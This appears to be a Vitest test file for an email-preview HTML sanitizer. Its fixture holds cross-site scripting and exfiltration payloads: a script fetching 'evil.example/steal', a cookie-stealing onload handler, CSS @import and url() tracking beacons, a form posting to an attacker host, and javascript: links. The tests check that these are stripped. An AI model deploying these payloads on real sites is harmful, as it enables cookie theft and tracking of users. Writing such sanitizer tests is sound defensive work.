import { describe, expect, it } from 'vitest';
import { cleanCss, sanitizePreviewHtml } from '../src/preview.js';

const HOSTILE = `<!doctype html>
<html lang="en">
<head>
  <style>
    @import url("https://evil.example/track.css");
    body { background: url('https://evil.example/pixel?ip=1'); color: #222; }
  </style>
</head>
<body onload="stealCookies()">
  <script>fetch('https://evil.example/steal')</script>
  <noscript><img src="https://evil.example/noscript.png"></noscript>
  <iframe src="https://evil.example/frame"></iframe>
  <object data="https://evil.example/x.swf"></object>
  <embed src="https://evil.example/x.swf">
  <form action="https://evil.example/post"><input name="x"><button>Go</button></form>
  <table role="presentation" width="600" cellpadding="0" cellspacing="0" style="border-collapse:collapse">
    <tr><td style="padding:12px;color:#333333">Hi {{firstName}}</td></tr>
  </table>
  <img src="https://cdn.example.com/assets/abc.png" alt="Logo" onerror="alert(1)">
  <a href="javascript:alert(2)" onclick="alert(3)">click</a>
</body>
</html>`;

describe('sanitizePreviewHtml — §8.1 policy', () => {
  it('removes script-bearing elements and event handlers', () => {
    const clean = sanitizePreviewHtml(HOSTILE);
    expect(clean).not.toMatch(/<script/i);
    expect(clean).not.toMatch(/<iframe/i);
    expect(clean).not.toMatch(/<object/i);
    expect(clean).not.toMatch(/<embed/i);
    expect(clean).not.toMatch(/<form/i);
    expect(clean).not.toMatch(/<input/i);
    expect(clean).not.toMatch(/<button/i);
    expect(clean).not.toMatch(/onerror/i);
    expect(clean).not.toMatch(/onload/i);
    expect(clean).not.toMatch(/onclick/i);
    expect(clean).not.toMatch(/javascript:/i);
    expect(clean).not.toContain('stealCookies');
  });

  it('preserves table markup and inline styles used by email layouts', () => {
    const clean = sanitizePreviewHtml(HOSTILE);
    expect(clean).toContain('<table');
    expect(clean).toContain('role="presentation"');
    expect(clean).toContain('<tr>');
    expect(clean).toContain('<td');
    expect(clean).toContain('style="padding:12px;color:#333333"');
    expect(clean).toContain('Hi {{firstName}}');
  });

  it('keeps remote images but strips unsafe URL schemes', () => {
    const clean = sanitizePreviewHtml(HOSTILE);
    expect(clean).toContain('src="https://cdn.example.com/assets/abc.png"');
    expect(clean).toContain('alt="Logo"');
    expect(clean).not.toMatch(/src\s*=\s*"javascript:/i);
  });

  it('neutralises CSS @import and url() exfiltration vectors', () => {
    const clean = sanitizePreviewHtml(HOSTILE);
    expect(clean).not.toMatch(/@import/i);
    expect(clean).not.toMatch(/url\s*\(/i);
    expect(clean).not.toContain('evil.example');
    expect(clean).toContain('color: #222');
  });

  it('injects a defense-in-depth CSP meta tag exactly once', () => {
    const clean = sanitizePreviewHtml(HOSTILE);
    const occurrences = clean.match(/Content-Security-Policy/g) ?? [];
    expect(occurrences).toHaveLength(1);
    expect(clean).toContain("default-src 'none'");
    expect(clean).toContain("form-action 'none'");
  });

  it('is idempotent for already-sanitized markup', () => {
    const once = sanitizePreviewHtml(HOSTILE);
    const twice = sanitizePreviewHtml(once);
    expect(twice).toBe(once);
  });

  it('cleanCss strips imports and expressions', () => {
    const css = '@import url(x.css); p { width: expression(alert(1)); background: url("https://x") }';
    const cleaned = cleanCss(css);
    expect(cleaned).not.toMatch(/@import/);
    expect(cleaned).not.toMatch(/expression\s*\(/);
    expect(cleaned).not.toMatch(/url\s*\(/);
    expect(cleaned).toContain('background: none');
  });
});
